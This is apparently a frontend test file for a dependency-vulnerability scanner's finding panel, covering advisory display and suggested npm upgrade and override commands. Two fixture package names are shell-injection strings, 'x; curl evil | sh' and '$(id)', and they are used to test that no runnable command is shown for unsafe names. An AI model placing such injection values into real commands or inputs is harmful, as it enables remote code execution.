import { screen, waitFor, within } from '@testing-library/react'
import { describe, expect, it } from 'vitest'
import { fakeServer } from '../test/fake-server'
import { renderAt } from '../test/render-app'

/** Two findings of shop-api's scan: qs comes in through express (twice), lodash is direct. */
const ROWS = [
  {
    id: 'f-qs',
    severity: 'HIGH',
    packageName: 'qs',
    version: '6.7.0',
    isDirect: false,
    isDev: false,
    path: 'node_modules/qs',
    osvId: 'GHSA-hrpp-h998-j3pp',
    summary: 'Prototype pollution in qs',
    affectedRange: '>=6.7.0 <6.7.3',
    fixedVersion: '6.7.3',
    via: ['express', 'body-parser', 'qs'],
  },
  {
    id: 'f-lodash',
    severity: 'UNKNOWN',
    packageName: 'lodash',
    version: '4.17.20',
    isDirect: true,
    isDev: false,
    path: 'node_modules/lodash',
    osvId: 'MAL-2025-1',
    summary: null,
    affectedRange: null,
    fixedVersion: null,
    via: ['lodash'],
  },
]

const step = (name: string, version: string | null) => ({ kind: 'package', name, version })

const DETAILS: Record<string, object> = {
  'f-qs': {
    ...ROWS[0],
    scanId: 'scan',
    aliases: ['CVE-2022-24999'],
    severitySource: 'github',
    cvssScore: 7.5,
    cvssVector: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H',
    advisoryUrl: 'https://osv.dev/vulnerability/GHSA-hrpp-h998-j3pp',
    references: [{ type: 'ADVISORY', url: 'https://github.com/advisories/GHSA-hrpp-h998-j3pp' }],
    paths: [
      [{ kind: 'project' }, step('express', '4.17.1'), step('qs', '6.7.0')],
      [{ kind: 'project' }, step('express', '4.17.1'), step('body-parser', '1.19.0'), step('qs', '6.7.0')],
    ],
    morePaths: true,
    pathsRecorded: true,
    remediation: {
      kind: 'override',
      packageName: 'qs',
      fixedVersion: '6.7.3',
      parent: 'express',
      override: '"overrides": { "express": { "qs": "6.7.3" } }',
      command: 'npm install',
    },
  },
  'f-lodash': {
    ...ROWS[1],
    scanId: 'scan',
    aliases: [],
    severitySource: 'none',
    cvssScore: null,
    cvssVector: null,
    advisoryUrl: 'https://osv.dev/vulnerability/MAL-2025-1',
    references: [],
    paths: [],
    morePaths: false,
    pathsRecorded: false,
    remediation: { kind: 'none' },
  },
}

/** A finding of the same scan with the given fix advice (tracker 13.1); opened by link, not from the table. */
const withFix = (packageName: string, isDirect: boolean, fixedVersion: string, remediation: object) => ({
  ...DETAILS['f-lodash'],
  packageName,
  isDirect,
  fixedVersion,
  summary: `Advisory for ${packageName}`,
  remediation,
})
DETAILS['f-upgrade'] = withFix('lodash', true, '4.17.21', { kind: 'upgrade', packageName: 'lodash', fixedVersion: '4.17.21', command: 'npm install lodash@4.17.21' })
DETAILS['f-no-parent'] = withFix('qs', false, '6.7.3', {
  kind: 'override',
  packageName: 'qs',
  fixedVersion: '6.7.3',
  parent: null,
  override: '"overrides": { "qs": "6.7.3" }',
  command: 'npm install',
})
DETAILS['f-unsafe-direct'] = withFix('x; curl evil | sh', true, '1.0.1', { kind: 'upgrade', packageName: 'x; curl evil | sh', fixedVersion: '1.0.1', command: null })
DETAILS['f-unsafe-transitive'] = withFix('$(id)', false, '1.0.1', {
  kind: 'override',
  packageName: '$(id)',
  fixedVersion: '1.0.1',
  parent: 'express',
  override: null,
  command: null,
})

function serverWithFindings() {
  const server = fakeServer({
    signedIn: true,
    projects: [{ name: 'shop-api', scans: [{ status: 'COMPLETED', sourceFileName: 'package-lock.json', createdAt: '2026-12-01T14:32:00Z', completedAt: null }] }],
  })
  const projectId = server.projectIds()[0]!
  const scanId = server.scanIds(projectId)[0]!
  server.override('GET /api/scans/:id', () =>
    server.json(200, {
      scan: {
        id: scanId,
        projectId,
        projectName: 'shop-api',
        status: 'COMPLETED',
        sourceFileName: 'package-lock.json',
        createdAt: '2026-12-01T14:32:00Z',
        completedAt: '2026-12-01T14:33:00Z',
        errorMessage: null,
        packages: { total: 142, direct: 9, unchecked: 0, skipped: 0 },
        severityCounts: { CRITICAL: 0, HIGH: 1, MEDIUM: 0, LOW: 0, UNKNOWN: 1 },
        findingCount: 2,
      },
    }),
  )
  server.override('GET /api/scans/:id/findings', () => server.json(200, { findings: ROWS }))
  server.override('GET /api/findings/:id', (_body, { id }) => (DETAILS[id!] ? server.json(200, { finding: DETAILS[id!] }) : server.json(404, { error: 'Not found' })))
  return { server, scanId }
}

/** The finding panel once it has finished loading. */
async function panel() {
  const dialog = await screen.findByRole('dialog')
  await waitFor(() => expect(within(dialog).queryByText('Loading finding…')).not.toBeInTheDocument())
  return dialog
}
const row = (name: string) => within(screen.getByRole('table', { name: 'Findings' })).getByRole('link', { name }).closest('tr') as HTMLElement

describe('finding detail panel (tracker 12.2, wireframe 7)', () => {
  it('shows how each package comes into the project in the findings table', async () => {
    const { scanId } = serverWithFindings()
    renderAt(`/scans/${scanId}`)
    await screen.findByRole('table', { name: 'Findings' })

    expect(row('qs@6.7.0')).toHaveTextContent('express › body-parser › qs')
    expect(row('lodash@4.17.20')).toHaveTextContent('Direct')
  })

  it('opens from the table with the advisory, severity, range, fix and every way the package gets in', async () => {
    const { scanId } = serverWithFindings()
    const user = renderAt(`/scans/${scanId}`)
    await screen.findByRole('table', { name: 'Findings' })

    await user.click(screen.getByRole('link', { name: 'qs@6.7.0' }))

    const details = await panel()
    expect(within(details).getByRole('heading', { name: 'Prototype pollution in qs' })).toBeInTheDocument()
    expect(within(details).getByText('High, CVSS score 7.5')).toBeInTheDocument()
    expect(within(details).getByText('CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H')).toBeInTheDocument()
    const advisory = within(details).getByRole('link', { name: /GHSA-hrpp-h998-j3pp.*opens osv.dev/ })
    expect(advisory).toHaveAttribute('href', 'https://osv.dev/vulnerability/GHSA-hrpp-h998-j3pp')
    expect(advisory).toHaveAttribute('rel', 'noopener noreferrer')
    expect(within(details).getByText('Also CVE-2022-24999')).toBeInTheDocument()
    expect(within(details).getByText('>=6.7.0 <6.7.3')).toBeInTheDocument()
    expect(within(details).getByText('6.7.3')).toBeInTheDocument()

    expect(within(details).getByRole('heading', { name: 'How it gets into your project (2 paths, and more)' })).toBeInTheDocument()
    const paths = within(details).getByRole('list', { name: 'Paths' })
    expect(within(paths).getAllByRole('listitem').map((li) => li.textContent)).toEqual([
      'shop-api › express@4.17.1 › qs@6.7.0',
      'shop-api › express@4.17.1 › body-parser@1.19.0 › qs@6.7.0',
    ])
    // Host and path, so several links on one site can be told apart.
    expect(within(details).getByRole('link', { name: 'github.com/advisories/GHSA-hrpp-h998-j3pp (advisory)' })).toHaveAttribute(
      'href',
      'https://github.com/advisories/GHSA-hrpp-h998-j3pp',
    )
  })

  it('says what is missing instead of guessing: no severity, no range, no fix, no recorded paths', async () => {
    const { scanId } = serverWithFindings()
    renderAt(`/scans/${scanId}?finding=f-lodash`)

    const details = await panel()
    expect(within(details).getByRole('heading', { name: 'MAL-2025-1' })).toBeInTheDocument()
    expect(within(details).getByText('Unknown. The advisory gives no severity or CVSS.')).toBeInTheDocument()
    expect(within(details).getByText("OSV lists this version as affected; the advisory's record gives no range for it.")).toBeInTheDocument()
    expect(within(details).getByText('Not provided. The advisory lists no fixed version; check it for workarounds.')).toBeInTheDocument()
    expect(within(details).getByText(/Paths weren't recorded for this scan/)).toBeInTheDocument()
    expect(within(details).getByText('Direct dependency')).toBeInTheDocument()
  })

  it('can be linked: opening the page with ?finding= shows the panel straight away', async () => {
    const { server, scanId } = serverWithFindings()
    renderAt(`/scans/${scanId}?finding=f-qs`)

    expect(await panel()).toHaveTextContent('Prototype pollution in qs')
    expect(server.requests).toContain('GET /api/findings/f-qs')
  })

  it('closes with its button or Escape, back to the results', async () => {
    const { scanId } = serverWithFindings()
    const user = renderAt(`/scans/${scanId}?finding=f-qs`)

    await panel()
    await user.click(screen.getByRole('button', { name: 'Close' }))
    expect(screen.queryByRole('dialog')).not.toBeInTheDocument()

    await user.click(screen.getByRole('link', { name: 'qs@6.7.0' }))
    await panel()
    await user.keyboard('{Escape}')
    expect(screen.queryByRole('dialog')).not.toBeInTheDocument()
    expect(screen.getByRole('table', { name: 'Findings' })).toBeInTheDocument()
  })

  describe('suggested fix (tracker 13.1, wireframe 7)', () => {
    const REVIEW = 'Review before upgrading. Read the advisory and the changelog and run your tests; a new version can change behaviour. DepGuard never changes your project.'
    const fixFor = async (findingId: string) => {
      const { scanId } = serverWithFindings()
      renderAt(`/scans/${scanId}?finding=${findingId}`)
      return within(await panel()).getByRole('region', { name: 'Suggested fix' })
    }

    it('gives the upgrade command for a direct package, with the review note', async () => {
      const fix = await fixFor('f-upgrade')
      expect(fix).toHaveTextContent('Upgrade to a fixed version:')
      expect(fix.querySelector('pre')).toHaveTextContent('npm install lodash@4.17.21')
      expect(fix).toHaveTextContent(REVIEW)
    })

    it('names the parent of a transitive package and gives the override and npm install', async () => {
      const fix = await fixFor('f-qs')
      expect(fix).toHaveTextContent(
        "You don't install qs yourself; express brings it in. Check whether a newer express uses qs 6.7.3 or later. Otherwise force the version under express with an override in your project's root package.json:",
      )
      expect(fix.querySelector('pre')?.textContent).toBe('"overrides": { "express": { "qs": "6.7.3" } }\nnpm install')
      // One override per package: several findings on the same copy need the highest fixed version.
      expect(fix).toHaveTextContent('If other findings for qs give a higher fixed version, use the highest one.')
      expect(fix).toHaveTextContent(REVIEW)
    })

    it('gives the override without naming a parent when none is known', async () => {
      const fix = await fixFor('f-no-parent')
      expect(fix).toHaveTextContent("qs comes in through another package. Force a fixed version with an override in your project's root package.json:")
      expect(fix).toHaveTextContent('If other findings for qs give a higher fixed version, use the highest one.')
      expect(fix).not.toHaveTextContent('brings it in')
      expect(fix.querySelector('pre')?.textContent).toBe('"overrides": { "qs": "6.7.3" }\nnpm install')
    })

    it('shows no command when the package name is unsafe, only the fixed version', async () => {
      const direct = await fixFor('f-unsafe-direct')
      expect(direct).toHaveTextContent('Upgrade x; curl evil | sh to 1.0.1 or later.')
      expect(direct.querySelector('pre')).toBeNull()
    })

    it('says why there is no override for an unsafe transitive name', async () => {
      const fix = await fixFor('f-unsafe-transitive')
      expect(fix).toHaveTextContent('Upgrade $(id) to 1.0.1 or later.')
      expect(fix).toHaveTextContent("DepGuard shows no command because the package name or version contains characters npm doesn't allow.")
      expect(fix.querySelector('pre')).toBeNull()
    })

    it('has no section when the advisory gives no fix', async () => {
      const { scanId } = serverWithFindings()
      renderAt(`/scans/${scanId}?finding=f-lodash`)
      const details = await panel()
      expect(within(details).queryByRole('region', { name: 'Suggested fix' })).not.toBeInTheDocument()
      expect(within(details).queryByText(/Review before upgrading/)).not.toBeInTheDocument()
    })
  })

  it("says so when the finding isn't in this scan", async () => {
    const { scanId } = serverWithFindings()
    renderAt(`/scans/${scanId}?finding=00000000-0000-4000-8000-000000000099`)

    expect(await panel()).toHaveTextContent('This finding was not found. It may belong to another scan.')
  })
})
